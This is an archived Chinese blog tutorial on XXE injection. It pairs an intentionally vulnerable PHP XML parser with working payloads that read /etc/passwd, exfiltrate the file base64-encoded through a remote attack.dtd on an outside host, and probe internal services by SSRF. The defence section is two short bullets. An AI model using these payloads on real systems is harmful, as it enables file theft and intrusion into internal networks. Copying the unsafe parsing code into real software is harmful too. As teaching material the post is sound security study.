---
title: XML实体注入漏洞攻与防
author: Tuuu Nya
blog_name: Tuuu Nya's blog
blog_url: http://www.hackersb.cn/
source_url: http://www.hackersb.cn/hacker/211.html
published_at: '2017-04-13'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- hexo
- hexo-theme
- hexo-blog
- xxe
- xml实体注入
summary: Security researcher
license: 版权归原作者所有
content_hash: sha256:0c97071d172a3cefa88e0da2d81b47c8b728e91aebdf2a1d21427563d7e41c7e
---

> **原文标题**：XML实体注入漏洞攻与防
> **作者 / 博客**：Tuuu Nya（[Tuuu Nya's blog](http://www.hackersb.cn/)）
> **原文链接**：<http://www.hackersb.cn/hacker/211.html>
> **发布日期**：2017-04-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 目录

1. XML基础
2. XML实体注入漏洞的几种姿势
3. 防御XML实体注入漏洞

## XML基础

XML是一种用于标记电子文件使其具有结构性的标记语言，用于标记电子文件使其具有结构性的标记语言，可以用来标记数据、定义数据类型，是一种允许用户对自己的标记语言进行定义的源语言。XML文档结构包括XML声明、DTD文档类型定义（可选）、文档元素。

XML技术基础我在这里将不在详细解读，有兴趣的小伙伴可以通过如下几个链接去学习XML基础：

- <https://www.xml.com/axml/axml.html>
- <http://www.w3school.com.cn/xml/index.asp>
- <https://www.ibm.com/developerworks/cn/xml/x-newxml/>

当然还是建议读者详细阅读以上任意一个文档并实践之后再继续往下看，以免造成知识跨度太大，看不懂或一知半解的情况。

## XML实体注入基础

当允许引用外部实体时，通过构造恶意内容，可导致读取任意文件、执行系统命令、探测内网端口、攻击内网网站等危害。

简单了解XML以后，我们知道要在XML中使用特殊字符，需要使用实体字符，也可以将一些可能多次会用到的短语(比如公司名称)设置为实体，然后就可以在内容中使用。

如下就声明了一个名为`coname`值为`QiHoo 360`的实体。

```
<!DOCTYPE UserData [ <!ENTITY coname "QiHoo 360" > ]>
```

要在XML中使用实体，使用`&coname;`即可。

为了演示漏洞，我们写一个简单的PHP脚本，如下：

```
<?php

$xml = file_get_contents("php://input");
$data = simplexml_load_string($xml);

foreach ($data as $key => $value){
	echo "您的" . translate($key) . "是" . $value . "<br>";
}

function translate($str){
	switch ($str){
		case "name":
			return "名字";
		case "wechat":
			return "微信";
		case "public_wechat":
			return "微信公众号";
		case "website":
			return "网站";
	}
}
```

假设这里我们希望用户输入的是：

```
<?xml version="1.0" encoding="utf-8" ?>
<user>
	<name>Striker</name>
	<wechat>strikersb</wechat>
	<public_wechat>sec_fe</public_wechat>
	<website>http://www.hackersb.cn</website>
</user>
```

然后就可以返回如下页面：

![2866086924](./images/01.webp)

### XML实体注入漏洞的几种姿势

方法1：

```
<!DOCTYPE a [ <!ENTITY b SYSTEM "file:///etc/passwd"> ]>
```

方法2：

```
<!DOCTYPE a [ <!ENTITY % d SYSTEM "http://www.hackersb.cn/attack.dtd"> %d; ]>
```

其中`attack.dtd`的内容为：

```
<!ENTITY b SYSTEM "file:///etc/passwd">
```

方法3：

```
<!DOCTYPE a SYSTEM "http://www.hackersb.cn/attack.dtd">
```

其中`attack.dtd`内容同上不变。

利用xml实体注入我们可以读取本地任意文件。

读取任意文件的思路大概就是引入一个实体，实体内容为本地文件。

使用我们如上说的任意一种方法即可实现，我这里使用第一个（因为最方便）。

构造payload如下：

```
<?xml version="1.0" encoding="utf-8" ?>
<!DOCTYPE a [ <!ENTITY b SYSTEM "file:///etc/passwd"> ]>
<user>
<name>Striker</name>
<wechat>strikersb</wechat>
<public_wechat>sec_fe</public_wechat>
<website>&b;</website>
</user>
```

提交后查看返回信息：

![2068216990](./images/02.webp)

可以看到成功读取了`/etc/passwd`文件。

如果我们实战中所在的场景下XML并没有回显，我们也可以使用另外一种方法读取文件。

```
<!DOCTYPE a [
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
<!ENTITY % dtd SYSTEM "http://www.hackersb.cn/attack.dtd">
%dtd;
%mydata;
]>
```

其中`attack.dtd`的内容为：

```
<!ENTITY % all
"<!ENTITY &#x25; mydata SYSTEM "http://www.hackersb.cn/?%file">"
>
```

发送payload以后就可以在`http://www.hackersb.cn/`的访问日志中看到请求且带上了`/etc/passwd`文件base64加密以后的内容：

![3823080255](./images/03.webp)

我们既然可以使用`file`协议读取本地文件，当然也可以使用`http`协议访问来造成SSRF攻击，甚至可以使用`gopher`协议。

具体能使用的协议主要取决于PHP，PHP默认支持file、http、ftp、php、compress、data、glob、phar、gopher协议。

如果PHP支持`except`模块，我们还可以利用`except`模块来执行系统命令。

简单的SSRF攻击实例如下：

```
<?xml version="1.0" encoding="utf-8" ?>
<!DOCTYPE a [ <!ENTITY b SYSTEM "http://127.0.0.1:1234/"> ]>
<user>
<name>Striker</name>
<wechat>strikersb</wechat>
<public_wechat>sec_fe</public_wechat>
<website>&b;</website>
</user>
```

然后就可以监听到访问了。

![3176503184](./images/04.webp)

SSRF攻击可以成功的话，我们自然可以进而攻击企业内网的系统。

其他更多的危害各位可以参考OWASP出的文档：

<https://www.owasp.org/images/5/5d/XML_Exteral_Entity_Attack.pdf>

## 防御XML实体注入漏洞

- 禁用XML使用外部实体
- 尽量不要让用户直接提交XML代码,如果一定要,请做好过滤。
